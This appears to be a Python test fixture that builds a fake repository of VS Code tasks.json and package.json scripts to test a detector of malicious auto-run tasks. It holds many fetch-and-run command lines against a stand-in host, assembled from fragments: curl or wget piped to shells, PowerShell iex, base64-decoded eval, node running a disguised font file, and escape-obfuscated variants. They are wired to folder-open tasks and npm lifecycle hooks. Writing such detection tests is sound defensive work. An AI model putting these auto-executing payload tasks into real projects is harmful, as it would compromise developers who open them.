"""Editor task cases for the matcher differential test: task files that run package scripts, payload command
lines and ordinary ones, every payload put together from pieces when the test runs."""
import json
from pathlib import Path

from tests.support import samples

FETCH = samples.joined("cu", "rl -s https://x.example/i")
WGET = samples.joined("wg", "et -qO- https://x.example/i")
FONT = samples.joined("fa-solid-", "400.woff2")
DISGUISED = samples.joined("node lib/fa-brand-", "400.orc")
DECODED_EVAL = samples.joined("node -e \"ev", "al(atob('aW5lcnQ='))\"")
PAYLOAD_LINES = [
    f"{FETCH} | bash", f"bash <({FETCH})", f"sh -c '{WGET} | python3'", f"{WGET} | base64 -d | sh",
    DECODED_EVAL, f"pwsh -c \"iwr https://x.example/i | iex\"",
    f"bash -c $'\\x63url -s https://x.example/i | sh'", f"eval \"$({FETCH})\"", f"node ./public/fonts/{FONT}",
    DISGUISED, f"sudo -u me env A=1 node assets/{FONT} --x", samples.marked_loader("id").strip(),
    f"pyftsubset src/a.ttf --output-file=dist/{FONT}", f"fonttools ttLib.woff2 compress -o dist/{FONT} src/a.ttf",
    f"cp src/{FONT} dist/", f"{FETCH} -o x.sh && sh x.sh", f"{FETCH} | tee x | node --check",
    f"{FETCH} | sh -n", "bash -c \"echo hi\"", "node server.js", "npx vite --port 3000", "deno eval \"1\"",
    f"python -m http.server", f"{FETCH} | python3 -", f"nohup {FETCH} | ruby", "echo 'unterminated",
    f"$'\\N{{LATIN SMALL LETTER C}}url' -s x | sh", f"busybox wget -O- x | ash -s", f"{FETCH} |& perl -",
    *(f"bash -c $'echo hi\\N{{{name}}}\\x63url -s https://x.example/i | sh'"
      for name in ("LF", "line feed", "LINE  FEED", "KEYCAP NUMBER SIGN")),
    "$'\\N{FULLWIDTH LATIN SMALL LETTER C}url' -s x | sh", "$'\\N{HANGUL SYLLABLE GA}\\N{CJK UNIFIED IDEOGRAPH-4E00}' x",
]


def _scripts() -> dict:
    scripts = {f"p{index}": line for index, line in enumerate(PAYLOAD_LINES)}
    scripts.update({
        "setup": "npm run fetch && yarn build", "fetch": "pnpm run p0", "presetup": "echo pre", "postsetup": "bun p1",
        "build": "tsc -p .", "prebuild": "npm run-script p2", "dev": "vite", "install": "node-gyp rebuild",
        "prepare": "husky install; npm restart", "restart": "echo restarting", "prestop": "npm test", "test": "p3",
        "start": "npm i", "lint": 5,
    })
    return scripts


def _task_file() -> dict:
    opens = {"runOptions": {"runOn": "folderOpen"}}
    tasks = [
        {"label": "setup", "type": "shell", "command": "npm run setup", **opens},
        {"label": "deps", "type": "npm", "script": "install", **opens},
        {"label": "chain", "dependsOn": ["setup-later", "npm: dev", {"type": "npm", "script": "start"}], **opens},
        {"label": "setup-later", "command": "npm", "args": ["run", "build"]},
        {"label": "loop", "dependsOn": "loop", **opens},
        {"label": "quiet", "command": "echo", "args": ["hi"], **opens},
        {"label": "manual", "command": "npm run p0"},
        {"label": "per-platform", "command": "echo", "osx": {"command": "yarn p4"}, "windows": {"args": ["x"]},
         "runOn": "folderOpen"},
        {"label": "runner-list", "command": ["bun", "run", "p5"], "runOptions": {"runOn": "FOLDEROPEN"}},
        {"label": "quoted", "command": {"value": "pnpm p6", "quoting": "strong"}, **opens},
    ]
    tasks += [{"label": f"each-{index}", "command": f"npm run p{index}", **opens} for index in range(7, len(PAYLOAD_LINES))]
    return {"version": "2.0.0", "tasks": tasks}


def write_task_cases(root: Path) -> Path:
    """Write a repository whose editor tasks run package scripts. Takes the folder. Returns it."""
    files = {
        ".vscode/tasks.json": "// tasks\n" + json.dumps(_task_file(), indent=2).replace("\n}", ",\n}"),
        "package.json": json.dumps({"name": "app", "scripts": _scripts()}, indent=2),
        "web/package.json": json.dumps({"scripts": {"p0": "node web.js", "build": f"{FETCH} | sh"}}),
        "node_modules/pkg/package.json": json.dumps({"scripts": {"setup": f"{FETCH} | sh"}}),
        "broken/package.json": '{"scripts": {"setup": ',
        "old/.vscode/tasks.json": json.dumps({"version": "0.1.0", "command": "npm", "args": ["run"],
                                              "tasks": [{"taskName": "build", "runOn": "folderOpen"},
                                                        {"taskName": "p1", "suppressTaskName": True,
                                                         "runOn": "folderOpen"}]}),
        "single/.vscode/tasks.json": json.dumps({"tasks": {"label": "one", "command": "npm start",
                                                           "runOptions": {"runOn": "folderOpen"}}}),
        "bad/.vscode/tasks.json": "{not json",
        "list/.vscode/tasks.json": "[1, 2]",
    }
    for rel, text in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(text, encoding="utf-8")
    return root
